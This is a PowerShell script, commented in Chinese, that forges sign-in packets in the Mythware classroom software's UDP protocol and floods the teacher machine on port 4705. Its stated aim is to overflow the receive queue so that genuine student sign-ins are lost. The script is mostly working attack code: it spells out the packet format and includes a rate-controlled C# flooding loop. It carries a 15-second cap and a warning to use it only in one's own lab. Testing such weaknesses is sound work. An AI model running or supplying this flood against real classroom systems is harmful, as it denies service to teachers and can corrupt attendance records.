<#
.SYNOPSIS
    极域(Mythware) 教师端签到接收路径可用性测试（限时限量灌包）

.DESCRIPTION
    用来回答一个问题：**教师端收签到报文时，接收路径能不能被打满、打满之后正常签到会不会丢。**

    机制很朴素：教师端在 UDP/4705 上收包是一个普通的 socket 接收队列。
    只要到达速率持续高于应用取包速率，队列就会溢出，溢出期间到达的报文被内核丢弃，
    而发送方收不到任何错误（UDP 本身无确认）。于是——

        「教师端接收不到签到」不需要劫持、不需要中间人、不需要改任何配置，
        只需要在这条链路上以足够速率灌包。

    本脚本只做**有上限**的验证：必须显式给时长，硬上限 15 秒；
    可选限速；默认复用同一个学号，避免把教师端签到列表灌成几万行。

    **仅限自有实验室环境使用。对着别人在用的系统跑这个，就是拒绝服务攻击。**

.PARAMETER Teacher
    教师机 IP。

.PARAMETER DurationMs
    灌包持续毫秒数。默认 2000，硬上限 15000。

.PARAMETER Pps
    目标速率（包/秒）。默认 2000；写 0 表示不限速（按本机能力打满）。

.PARAMETER InnerIp
    报文内层 IP。必须填教师端在线学生表里的 IP，否则教师端可能提前短路。
    默认取本机出口 IP。

.PARAMETER Sid
    灌包时反复使用的学号，默认 2025001。填一个**已存在**的学号，
    教师端只会反复刷新同一行，不会把列表撑爆。

.PARAMETER Name
    与 -Sid 配套的姓名，默认 TESTUSER。

.PARAMETER Port
    目标端口，默认 4705。

.EXAMPLE
    # 温和：2 秒、2000 包/秒，复用 2025001 这一行
    .\signin_flood.ps1 -Teacher 192.168.100.108

.EXAMPLE
    # 加压：5 秒不限速（慎用，可能打死教师端进程）
    .\signin_flood.ps1 -Teacher 192.168.100.108 -DurationMs 5000 -Pps 0
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)][string]$Teacher,

    [ValidateRange(100, 15000)][int]$DurationMs = 2000,
    [ValidateRange(0, 500000)][int]$Pps = 2000,

    [string]$InnerIp,
    [string]$Sid  = '2025001',
    [string]$Name = 'TESTUSER',

    [int]$Port = 4705
)

$ErrorActionPreference = 'Stop'

$MAX_MS = 15000

# ---------------------------------------------------------------- 组包（与 signin_batch.ps1 同源）
$MAGIC      = [byte[]](0x44, 0x4D, 0x4F, 0x43)
$VERSION    = [BitConverter]::GetBytes([uint32]0x00010000)
$CONST_4E20 = [BitConverter]::GetBytes([uint32]0x00004E20)
$CLASS_CMD  = [BitConverter]::GetBytes([uint32]0x00000200)
$CMD_NAME   = [BitConverter]::GetBytes([uint32]0x0000001B)
$SUB_SIGNIN = [BitConverter]::GetBytes([uint32]6)

function ConvertTo-FixedUtf16([string]$text, [int]$fieldLen) {
    if ($null -eq $text) { $text = '' }
    $raw = [Text.Encoding]::Unicode.GetBytes($text)
    $maxBytes = $fieldLen - 2
    if ($raw.Length -gt $maxBytes) { $raw = $raw[0..($maxBytes - 1)] }
    $buf = New-Object byte[] $fieldLen
    [Array]::Copy($raw, $buf, $raw.Length)
    return $buf
}

function New-SigninPacket {
    param([byte[]]$InnerIp, [string]$StudentId, [string]$StudentName, [byte[]]$Guid)

    $bs = New-Object System.IO.MemoryStream
    $bs.Write($InnerIp, 0, 4)
    $f1 = ConvertTo-FixedUtf16 $StudentId 128;  $bs.Write($f1, 0, $f1.Length)
    $f2 = ConvertTo-FixedUtf16 $StudentName 256; $bs.Write($f2, 0, $f2.Length)
    $bs.Write([byte[]]@(0x00, 0x70), 0, 2)
    $body = $bs.ToArray()
    $total = 0x3C + $body.Length

    $ms = New-Object System.IO.MemoryStream
    $ms.Write($MAGIC, 0, 4)
    $ms.Write($VERSION, 0, 4)
    $ms.Write([BitConverter]::GetBytes([uint32]($total - 0x1C)), 0, 4)
    $ms.Write($Guid, 0, 16)
    $ms.Write($CONST_4E20, 0, 4)
    $ms.Write($InnerIp, 0, 4)
    $ms.Write([BitConverter]::GetBytes([uint32]($total - 0x29)), 0, 4)
    $ms.Write([BitConverter]::GetBytes([uint32]($total - 0x29)), 0, 4)
    $ms.Write($CLASS_CMD, 0, 4)
    $ms.Write([byte[]]::new(4), 0, 4)
    $ms.Write($CMD_NAME, 0, 4)
    $ms.Write($SUB_SIGNIN, 0, 4)
    $ms.Write($body, 0, $body.Length)
    $ms.ToArray()
}

# ---------------------------------------------------------------- 本机出口 IP
function Get-LocalIpBytes([string]$target) {
    $s = New-Object System.Net.Sockets.Socket(
        [System.Net.Sockets.AddressFamily]::InterNetwork,
        [System.Net.Sockets.SocketType]::Dgram,
        [System.Net.Sockets.ProtocolType]::Udp)
    try {
        $s.Connect([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($target), $Port))
        return ([System.Net.IPEndPoint]$s.LocalEndPoint).Address.GetAddressBytes()
    } finally { $s.Close() }
}

Add-Type -TypeDefinition @"
using System;
using System.Diagnostics;
using System.Net;
using System.Net.Sockets;
using System.Threading;

public static class MwFlood {
    public static long Run(string ip, int port, byte[] pkt, int durationMs, int pps) {
        IPEndPoint ep = new IPEndPoint(IPAddress.Parse(ip), port);
        long n = 0;
        using (Socket s = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, ProtocolType.Udp)) {
            try { s.SendBufferSize = 1 << 20; } catch { }
            s.Bind(new IPEndPoint(IPAddress.Any, 0));
            Stopwatch sw = Stopwatch.StartNew();
            double intervalTicks = pps > 0 ? (double)Stopwatch.Frequency / (double)pps : 0.0;
            double nextAt = 0.0;
            while (sw.ElapsedMilliseconds < durationMs) {
                if (pps > 0) {
                    nextAt = n * intervalTicks;
                    while (sw.ElapsedTicks < nextAt) { Thread.SpinWait(40); }
                }
                try { s.SendTo(pkt, ep); } catch (SocketException) { }
                n++;
            }
            sw.Stop();
        }
        return n;
    }
}
"@ -ErrorAction Stop

# ---------------------------------------------------------------- 主流程
$pkt = New-SigninPacket -InnerIp $(if ($InnerIp) { [System.Net.IPAddress]::Parse($InnerIp).GetAddressBytes() } else { Get-LocalIpBytes $Teacher }) `
                        -StudentId $Sid -StudentName $Name -Guid (New-Object byte[] 16)

Write-Host ""
Write-Host "==================== 限时灌包（仅限自有实验室）====================" -ForegroundColor Yellow
Write-Host ("  目标        : {0}:{1}/udp" -f $Teacher, $Port)
Write-Host ("  报文        : {0} 字节，内层 IP 取自报文头 {1}.{2}.{3}.{4}" -f $pkt.Length, $pkt[0x20], $pkt[0x21], $pkt[0x22], $pkt[0x23])
Write-Host ("  身份        : 学号={0} 姓名={1}（固定复用，避免灌爆签到列表）" -f $Sid, $Name)
Write-Host ("  时长/速率   : {0} ms，{1} 包/秒" -f $DurationMs, $(if ($Pps -eq 0) { '不限速' } else { $Pps }))
Write-Host ("  预计上限    : 约 {0} 个报文 / {1:N1} MB" -f $(if ($Pps -eq 0) { '按本机能力' } else { $Pps * $DurationMs / 1000 }), $(if ($Pps -eq 0) { 0 } else { $Pps * $DurationMs / 1000 * $pkt.Length / 1MB }))
Write-Host "=================================================================" -ForegroundColor Yellow
Write-Host ""

$sw = [Diagnostics.Stopwatch]::StartNew()
$sent = [MwFlood]::Run($Teacher, $Port, $pkt, $DurationMs, $Pps)
$sw.Stop()

$sec = [Math]::Max(0.001, $sw.Elapsed.TotalSeconds)
Write-Host ("[done] 实发 {0} 个报文，用时 {1:N2} s，实际速率 {2:N0} 包/秒，{3:N1} MB" -f `
    $sent, $sec, ($sent / $sec), ($sent * $pkt.Length / 1MB)) -ForegroundColor Green
Write-Host "[next] 立刻看教师端「签到信息」列表：灌包期间发出的标记学号在不在"
